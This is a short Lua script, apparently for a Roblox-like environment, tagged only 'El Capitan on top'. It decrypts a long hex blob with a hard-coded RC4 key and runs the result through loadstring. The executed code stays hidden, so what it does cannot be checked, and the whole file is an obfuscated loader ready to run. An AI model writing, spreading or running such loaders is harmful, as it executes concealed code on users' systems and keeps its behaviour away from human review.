--[[ ⚓ El Capitan on top ]]
local k="760709573eeba0f3d748930a076dadc611dfdf99d5e2b1547c664fadbac61e7b"
local d="437d8e1258a40184fbbc284bc42bf0973a5df891350a6147c260cc5791a154cb54886e2107f9d6bf8ddbe28dd07db499ff2b9047a14f3a312242e926d30147be2a7b74c53eae4d0afe250d747eae570b6afdf85ab7ac2085d4a34dba20514efc4494efacba1fd527fa6a0e934a40fcc9e5ea81c5a2924474b7425abcf9b0ce2561d012693694165faf7a7436f915139efc75586f8943b451570011cac5b4038f45439ae4f4fd0bcb3d879bf533abeb8b0fa53682a6b1f63b5cc51e89414233064df42cfe90d79479cce3842a4522ff576db4378c84d4efb720d1e08b5f3ca243bbc928ff14be9f03e98ae4735e620af5ca5bbe51f14cf6209f7edb3215201e09567d68d0f55679e275993bcdcbc465fc1faf1901f6de8b13c7813960e3b340153a0b529cfb0ac1cd9f7fdbf06645628307d9b12d53a05aa221bca777913834123d5d7eadef7d0c0cd8b6de5776e3bf30003878c50a341585c87e1ac2852a0b3cfa2e7f43c648ed7af8be4f2eebdfe20db625b5cdbb2da6a330282479b20fa3d8ab19779c7ed04f2a46041e5b0d2531a9b3efeaa7dc8c854b1248e18891f1561c18c2e5b79f7b6173ef848030907f859c8fd3e5dd7c56e2e950eb5cb96c340d0ddce062769caf4a1bffd4febce6a05e0604785ed6d0c9fb96c8880e114c662d09b29025"
local function hx(s)
  local r={}
  for i=1,#s,2 do r[#r+1]=tonumber(s:sub(i,i+1),16) end
  return r
end
local function rc4(key,data)
  local S={}
  for i=0,255 do S[i]=i end
  local j=0
  for i=0,255 do
    j=(j+S[i]+key[i%#key+1])%256
    S[i],S[j]=S[j],S[i]
  end
  local out={}
  local i,j=0,0
  for n=1,#data do
    i=(i+1)%256
    j=(j+S[i])%256
    S[i],S[j]=S[j],S[i]
    local t=(S[i]+S[j])%256
    out[n]=string.char(bit32.bxor(data[n],S[t]))
  end
  return table.concat(out)
end
local kb=hx(k)
local db=hx(d)
local src=rc4(kb,db)
local fn,err=loadstring(src)
if not fn then error(err) end
fn()
